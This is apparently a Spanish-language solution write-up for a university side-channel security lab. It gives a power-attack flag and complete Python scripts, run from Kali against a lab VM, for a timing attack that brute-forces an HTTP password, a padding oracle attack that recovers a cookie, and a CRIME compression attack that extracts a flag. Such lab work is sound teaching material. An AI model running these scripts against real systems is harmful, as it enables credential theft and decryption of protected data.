# C3 - Side Channels

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

📍 **Todo este archivo corre en Kali** — todos los ataques son por HTTP hacia la VM
(`10.168.192.7`), no hace falta SSH en ningún punto.

## 1. Power Attack

No necesita script: se leen los bits del diagrama SVG a mano y se agrupan de 8 en 8.
Resultado: `seclab{power attack}`

---

## 2. Timing Attack

Objetivo: Explotar diferencias de tiempo en la validación de contraseñas.

> **Qué lo hacía lento/colgado**: `requests.get()` sin sesión abre una conexión TCP **nueva**
> en cada request. El server del lab es single-thread y se satura de conexiones → se cuelga en
> `sock.connect()`. La clave es una `requests.Session()` con keep-alive: reusa **una sola**
> conexión TCP para los miles de requests. Eso lo acelera ~10x y de paso elimina los cuelgues.
>
> **Ojo con esto**: una vez sacado el ruido de reconectar TCP, se vio que el "salto" grande que
> parecía haber entre el carácter correcto y el resto (13ms vs 2.7ms) **era ese mismo ruido de
> conexión**, no la señal real. El enunciado lo dice: el loop extra lo hace "ligeramente" más
> lento — la señal real es chica (fracciones de ms) y queda tapada por el jitter normal de red.
> Con pocas muestras (5) el resultado sale, pero puede estar mal (nos pasó: dio una password que
> el server rechazó). La solución: medir barato primero y, **solo cuando el resultado quede
> ambiguo** (el candidato ganador no se despega claramente del segundo), repetir la medición con
> muchas más muestras pero nada más que sobre los 5 candidatos más prometedores — así no hay que
> gastar miles de requests de más en las posiciones donde la señal ya es clara.
>
> **Otro posible problema (preventivo)**: el enunciado avisa que el password siempre tiene 12
> caracteres y que mandar un candidato más corto podría hacer que el server lo rechace por
> longitud antes de comparar carácter a carácter — eso tapa la señal de timing por completo. No
> nos pasó en la práctica (el server comparó igual), pero el script ahora paddea cada candidato
> a los 12 caracteres (con `X` de relleno, que no pertenece al alfabeto de la password real) para
> no depender de que el chequeo de longitud sea laxo.
>
> **Se cuelga en `sock.connect()` incluso en el warmup (Kali, Python 3.14)**: el `timeout=TIMEOUT`
> que se le pasa a `requests` no siempre llega hasta el socket real en este combo de versiones —
> `requests`/`urllib3` arman el timeout en una capa intermedia y, si algo en esa cadena lo pierde,
> el `connect()` de bajo nivel queda bloqueado sin límite (hay que matarlo a mano con Ctrl+C). El
> fix es **no confiar en que `requests` lo propague**: fijar `socket.setdefaulttimeout(...)` a
> nivel de proceso, que aplica a *todo* socket nuevo sin pasar por la lógica de `requests`. Además
> se agregó un chequeo de conectividad al arrancar (con mensaje claro si el lab no está levantado
> o la VPN/red no llega) para no confundir "está colgado" con "no hay red hasta el target".

### Crear el script

```bash
cat > /tmp/timing.py << 'EOF'
import socket
import sys

import requests
import string

URL = "http://10.168.192.7:7138"
PASSWORD_LENGTH = 12
PAD_CHAR = "X"        # relleno para mandar siempre 12 caracteres (evita rechazo por longitud)
BASE_REPEATS = 25     # primera pasada, barata, sobre los 62 caracteres
REFINE_REPEATS = 150  # segunda pasada, solo si hay ambiguedad, sobre 5 candidatos
MARGIN = 1.15         # si top1 < top2 * MARGIN, se considera ambiguo
TIMEOUT = (3, 5)      # (connect, read) segundos, para requests
SOCKET_TIMEOUT = 5    # segundos, blindaje a nivel de socket (no depende de que requests lo propague)
CHARS = string.ascii_lowercase + string.ascii_uppercase + string.digits

socket.setdefaulttimeout(SOCKET_TIMEOUT)  # aplica a TODO socket nuevo del proceso, pase lo que pase

session = requests.Session()  # keep-alive: reusa UNA conexion TCP para todo (10x mas rapido)

def check_connectivity():
    host, port = "10.168.192.7", 7138
    try:
        with socket.create_connection((host, port), timeout=SOCKET_TIMEOUT):
            pass
    except OSError as exc:
        print(f"[!] No se puede conectar a {host}:{port}: {exc}", file=sys.stderr)
        print("[!] Revisá que la VM/lab este levantada y que tengas red/VPN hasta ahi "
              f"(probá: curl -i http://{host}:{port}/)", file=sys.stderr)
        sys.exit(1)

def padded(candidate: str) -> str:
    # Siempre 12 caracteres: así nunca se rechaza por longitud antes de comparar.
    return candidate + PAD_CHAR * (PASSWORD_LENGTH - len(candidate))

def sample(candidate: str, repeats: int):
    best = None
    for _ in range(repeats):
        try:
            r = session.get(URL, auth=("admin", padded(candidate)), timeout=TIMEOUT)
        except requests.exceptions.RequestException:
            continue  # request puntual fallida: la descartamos y seguimos
        if r.status_code != 401:
            return None, r  # contraseña encontrada (solo puede pasar en la última posición)
        t = r.elapsed.total_seconds()
        if best is None or t < best:
            best = t
    return best, None

def measure_all(password: str, repeats: int):
    scores = []
    for c in CHARS:
        t, r = sample(password + c, repeats)
        if r is not None:
            return None, password + c
        if t is not None:
            scores.append((t, c))
    return scores, None

def main():
    password = ""

    print("[*] Chequeando conectividad...")
    check_connectivity()
    print("[*] Conectividad OK")

    # Warmup: saca el connection start lento de la primera request de la sesion
    print("[*] Warmup...")
    for i in range(10):
        try:
            session.get(URL, auth=("admin", "x"), timeout=TIMEOUT)
        except requests.exceptions.RequestException as exc:
            print(f"    warmup {i+1}/10 fallo (ignorado): {exc}")
    print("[*] Warmup listo, arrancando ataque")

    while len(password) < 12:
        scores, found = measure_all(password, BASE_REPEATS)
        if found:
            print(found)
            return
        if not scores:
            continue  # toda la posicion fallo: reintentar sin avanzar

        scores.sort(reverse=True)
        top1_t, top1_c = scores[0]
        top2_t = scores[1][0] if len(scores) > 1 else 0
        ambiguous = top2_t > 0 and top1_t < top2_t * MARGIN

        if ambiguous:
            # Refinar solo los 5 candidatos mas prometedores con muchas mas muestras
            candidates = [c for _, c in scores[:5]]
            refined = []
            for c in candidates:
                t, r = sample(password + c, REFINE_REPEATS)  # sample() paddea a 12 por dentro
                if r is not None:
                    print(password + c)
                    return
                if t is not None:
                    refined.append((t, c))
            refined.sort(reverse=True)
            best_c = refined[0][1]
            detail = ", ".join(f"{c!r}:{t*1000:.2f}ms" for t, c in refined[:3])
            tag = "refinado"
        else:
            best_c = top1_c
            detail = ", ".join(f"{c!r}:{t*1000:.2f}ms" for t, c in scores[:3])
            tag = "directo"

        password += best_c
        print(f"[{len(password):02d}/12] password={password}  ({tag}) top=[{detail}]")

    print(password)

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

Las posiciones con señal clara se resuelven con 25 muestras (barato). Las ambiguas gastan 150
muestras pero solo en 5 candidatos, no en los 62 — así el costo total se mantiene bajo aunque
haya varias posiciones dudosas. Mirá la etiqueta `(directo)` vs `(refinado)` en cada línea para
saber si tuvo que reforzar la medición:

```bash
python3 /tmp/timing.py
```

### Verificar la contraseña encontrada

Reemplazá `PASSWORD` por lo que imprimió `timing.py` (no es un valor fijo, lo calcula el script):

```bash
curl -u admin:PASSWORD http://10.168.192.7:7138
```

---

## 3. Padding Oracle Attack

### Crear el script

```bash
cat > /tmp/padding_oracle.py << 'EOF'
import binascii
import requests

BASE: str = "http://10.168.192.7:7195"

def get_q() -> tuple[bytes, bytearray]:
    r: requests.Response = requests.get(f"{BASE}/encrypt")
    r.raise_for_status()
    b: bytes = binascii.unhexlify(r.text.strip())
    nonce: bytes = b[:12]
    c_bytes: bytearray = bytearray(b[12:])
    return nonce, c_bytes

def get_oracle(nonce: bytes, c_bytes: bytearray) -> int:
    r: requests.Response = requests.get(f"{BASE}/verify", params={"q": (nonce + c_bytes).hex()})
    return r.status_code

def recover_cookie() -> bytes:
    nonce, c = get_q()
    rec: list[int] = [0] * 15
    t_prev: int = 0x01

    for k in range(1, 16):
        t: int = k + 1
        base: bytearray = bytearray(c)
        delta_all: int = t_prev ^ t
        for j in range(k):
            base[-1 - j] ^= delta_all
        idx: int = -1 - k
        for g in range(256):
            trial: bytearray = bytearray(base)
            trial[idx] ^= g ^ t
            s = get_oracle(nonce, trial)
            if s in (403, 200):
                rec[-k] = g
                c = trial
                t_prev = t
                break
        val: int = rec[-k]
        print(f"[{k:02d}/15] {chr(val)} (0x{val:02x})")
    return bytes(rec)

def get_flag(cookie: str) -> None:
    r: requests.Response = requests.get(f"{BASE}/flag", params={"q": cookie}, timeout=(3, 10))
    print("\n/flag ->", r.status_code, "->", r.text.strip())

def main() -> None:
    cookie: str = recover_cookie().decode("utf-8")
    print("-------------------------------")
    print("Cookie:", cookie)
    get_flag(cookie)

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

```bash
python3 /tmp/padding_oracle.py
```

---

## 4. CRIME Attack

### Crear el script

```bash
cat > /tmp/crime.py << 'EOF'
import requests, string

URL = "http://10.168.192.7:7422"
ALPH = string.ascii_letters + string.digits + " -<>{}"
K = 8

def L(q):
    return int(requests.get(URL, params={"q": q}).headers["Content-Length"])

known = "seclab{"

while len(known) < 23:
    base = L(known * K)
    best = min((L((known + c) * K) - base, c) for c in ALPH if c not in known)[1]
    known += best
    print(known)
EOF
```

### Correrlo

```bash
python3 /tmp/crime.py
```
